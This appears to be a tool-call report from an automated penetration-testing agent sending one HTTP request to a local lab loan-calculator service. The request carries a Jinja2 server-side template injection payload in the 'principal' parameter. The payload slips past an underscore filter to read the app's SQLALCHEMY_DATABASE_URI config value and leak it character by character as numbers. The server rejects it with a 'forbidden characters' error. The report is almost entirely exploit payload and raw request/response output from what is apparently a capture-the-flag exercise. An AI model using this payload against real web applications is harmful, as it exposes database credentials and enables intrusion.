# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-21
- **Identifier**: uri_all_positions_char_sequenc
- **Call ID**: 3JDagB1AdKvu85zQsoYGm27lUpN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ 'URI)s' % config%}{%for c in val%}{%if c=='s'%}{%print(11)%}{%endif%}{%if c=='A'%}{%print(12)%}{%endif%}{%if c=='B'%}{%print(13)%}{%endif%}{%if c=='C'%}{%print(14)%}{%endif%}{%if c=='D'%}{%print(15)%}{%endif%}{%if c=='E'%}{%print(16)%}{%endif%}{%if c=='H'%}{%print(17)%}{%endif%}{%if c=='I'%}{%print(18)%}{%endif%}{%if c=='L'%}{%print(19)%}{%endif%}{%if c=='M'%}{%print(21)%}{%endif%}{%if c=='N'%}{%print(22)%}{%endif%}{%if c=='O'%}{%print(23)%}{%endif%}{%if c=='P'%}{%print(24)%}{%endif%}{%if c=='Q'%}{%print(25)%}{%endif%}{%if c=='R'%}{%print(26)%}{%endif%}{%if c=='S'%}{%print(27)%}{%endif%}{%if c=='T'%}{%print(28)%}{%endif%}{%if c=='U'%}{%print(29)%}{%endif%}{%if c=='V'%}{%print(31)%}{%endif%}{%if c=='W'%}{%print(32)%}{%endif%}{%if c=='X'%}{%print(33)%}{%endif%}{%if c=='Y'%}{%print(34)%}{%endif%}{%if c=='Z'%}{%print(35)%}{%endif%}{%if c=='a'%}{%print(36)%}{%endif%}{%if c=='b'%}{%print(37)%}{%endif%}{%if c=='c'%}{%print(38)%}{%endif%}{%if c=='d'%}{%print(41)%}{%endif%}{%if c=='e'%}{%print(42)%}{%endif%}{%if c=='f'%}{%print(43)%}{%endif%}{%if c=='g'%}{%print(44)%}{%endif%}{%if c=='h'%}{%print(45)%}{%endif%}{%if c=='i'%}{%print(46)%}{%endif%}{%if c=='j'%}{%print(47)%}{%endif%}{%if c=='k'%}{%print(48)%}{%endif%}{%if c=='l'%}{%print(49)%}{%endif%}{%if c=='m'%}{%print(51)%}{%endif%}{%if c=='n'%}{%print(52)%}{%endif%}{%if c=='o'%}{%print(53)%}{%endif%}{%if c=='p'%}{%print(54)%}{%endif%}{%if c=='q'%}{%print(55)%}{%endif%}{%if c=='r'%}{%print(56)%}{%endif%}{%if c=='t'%}{%print(57)%}{%endif%}{%if c=='u'%}{%print(58)%}{%endif%}{%if c=='v'%}{%print(59)%}{%endif%}{%if c=='w'%}{%print(61)%}{%endif%}{%if c=='x'%}{%print(62)%}{%endif%}{%if c=='y'%}{%print(63)%}{%endif%}{%if c=='z'%}{%print(64)%}{%endif%}{%if c=='%%'%}{%print(65)%}{%endif%}{%if c=='1'%}{%print(66)%}{%endif%}{%if c=='2'%}{%print(67)%}{%endif%}{%if c=='3'%}{%print(68)%}{%endif%}{%if c=='4'%}{%print(69)%}{%endif%}{%if c=='5'%}{%print(71)%}{%endif%}{%if c=='6'%}{%print(72)%}{%endif%}{%if c=='7'%}{%print(73)%}{%endif%}{%if c=='8'%}{%print(74)%}{%endif%}{%if c=='9'%}{%print(75)%}{%endif%}{%if c=='0'%}{%print(76)%}{%endif%}{%if c==' '%}{%print(77)%}{%endif%}{%if c=='-'%}{%print(78)%}{%endif%}{%if c=='_'%}{%print(79)%}{%endif%}{%if c=='.'%}{%print(81)%}{%endif%}{%if c=='/'%}{%print(82)%}{%endif%}{%if c==':'%}{%print(83)%}{%endif%}{%if c=='='%}{%print(84)%}{%endif%}{%if c=='@'%}{%print(85)%}{%endif%}{%if c=='#'%}{%print(86)%}{%endif%}{%if c=='$'%}{%print(87)%}{%endif%}{%if c=='&'%}{%print(88)%}{%endif%}{%if c=='*'%}{%print(89)%}{%endif%}{%if c=='f'%}{%print(91)%}{%endif%}{%endfor%}{%print(0)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (5625 bytes, truncated to 5KB):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25if+c%3D%3D%27s%27%25%7D%7B%25print%2811%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27A%27%25%7D%7B%25print%2812%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27B%27%25%7D%7B%25print%2813%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27C%27%25%7D%7B%25print%2814%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27D%27%25%7D%7B%25print%2815%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27E%27%25%7D%7B%25print%2816%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27H%27%25%7D%7B%25print%2817%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27I%27%25%7D%7B%25print%2818%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27L%27%25%7D%7B%25print%2819%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27M%27%25%7D%7B%25print%2821%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27N%27%25%7D%7B%25print%2822%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27O%27%25%7D%7B%25print%2823%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27P%27%25%7D%7B%25print%2824%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27Q%27%25%7D%7B%25print%2825%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27R%27%25%7D%7B%25print%2826%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27S%27%25%7D%7B%25print%2827%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27T%27%25%7D%7B%25print%2828%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27U%27%25%7D%7B%25print%2829%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27V%27%25%7D%7B%25print%2831%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27W%27%25%7D%7B%25print%2832%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27X%27%25%7D%7B%25print%2833%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27Y%27%25%7D%7B%25print%2834%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27Z%27%25%7D%7B%25print%2835%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27a%27%25%7D%7B%25print%2836%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27b%27%25%7D%7B%25print%2837%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27c%27%25%7D%7B%25print%2838%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27d%27%25%7D%7B%25print%2841%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27e%27%25%7D%7B%25print%2842%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27f%27%25%7D%7B%25print%2843%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27g%27%25%7D%7B%25print%2844%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27h%27%25%7D%7B%25print%2845%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27i%27%25%7D%7B%25print%2846%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27j%27%25%7D%7B%25print%2847%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27k%27%25%7D%7B%25print%2848%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27l%27%25%7D%7B%25print%2849%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27m%27%25%7D%7B%25print%2851%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27n%27%25%7D%7B%25print%2852%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27o%27%25%7D%7B%25print%2853%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27p%27%25%7D%7B%25print%2854%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27q%27%25%7D%7B%25print%2855%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27r%27%25%7D%7B%25print%2856%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27t%27%25%7D%7B%25print%2857%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27u%27%25%7D%7B%25print%2858%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27v%27%25%7D%7B%25print%2859%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27w%27%25%7D%7B%25print%2861%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27x%27%25%7D%7B%25print%2862%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27y%27%25%7D%7B%25print%2863%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27z%27%25%7D%7B%25print%2864%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%25%25%27%25%7D%7B%25print%2865%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%271%27%25%7D%7B%25print%2866%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%272%27%25%7D%7B%25print%2867%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%273%27%25%7D%7B%25print%2868%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%274%27%25%7D%7B%25print%2869%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%275%27%25%7D%7B%25print%2871%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%276%27%25%7D%7B%25print%2872%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%277%27%25%7D%7B%25print%2873%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%278%27%25%7D%7B%25print%2874%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%279%27%25%7D%7B%25print%2875%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%270%27%25%7D%7B%25print%2876%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27+%27%25%7D%7B%25print%2877%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27-%27%25%7D%7B%25print%2878%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27_%27%25%7D%7B%25print%2879%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27.%27%25%7D%7B%25print%2881%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%2F%27%25%7D%7B%25print%2882%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%3A%27%25%7D%7B%25print%2883%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%3D%27%25%7D%7B%25print%2884%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%40%27%25%7D%7B%25print%2885%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%23%27%25%7D%7B%25print%2886%29%25%7D%7B%25endif%25%7D%7B%25if+c%3D%3D%27%24%27%25%7D%7B%25print%2887%29%25%7D%7B%25endif%25%7D%7B%25if+
... (truncated, full request saved to file)
[info] remote 127.0.0.1:32848 is open
[info] dns: 920ns, connect: 488.99µs, server: 7.296255ms, total: 8.746369ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-255069794.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:30:01 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
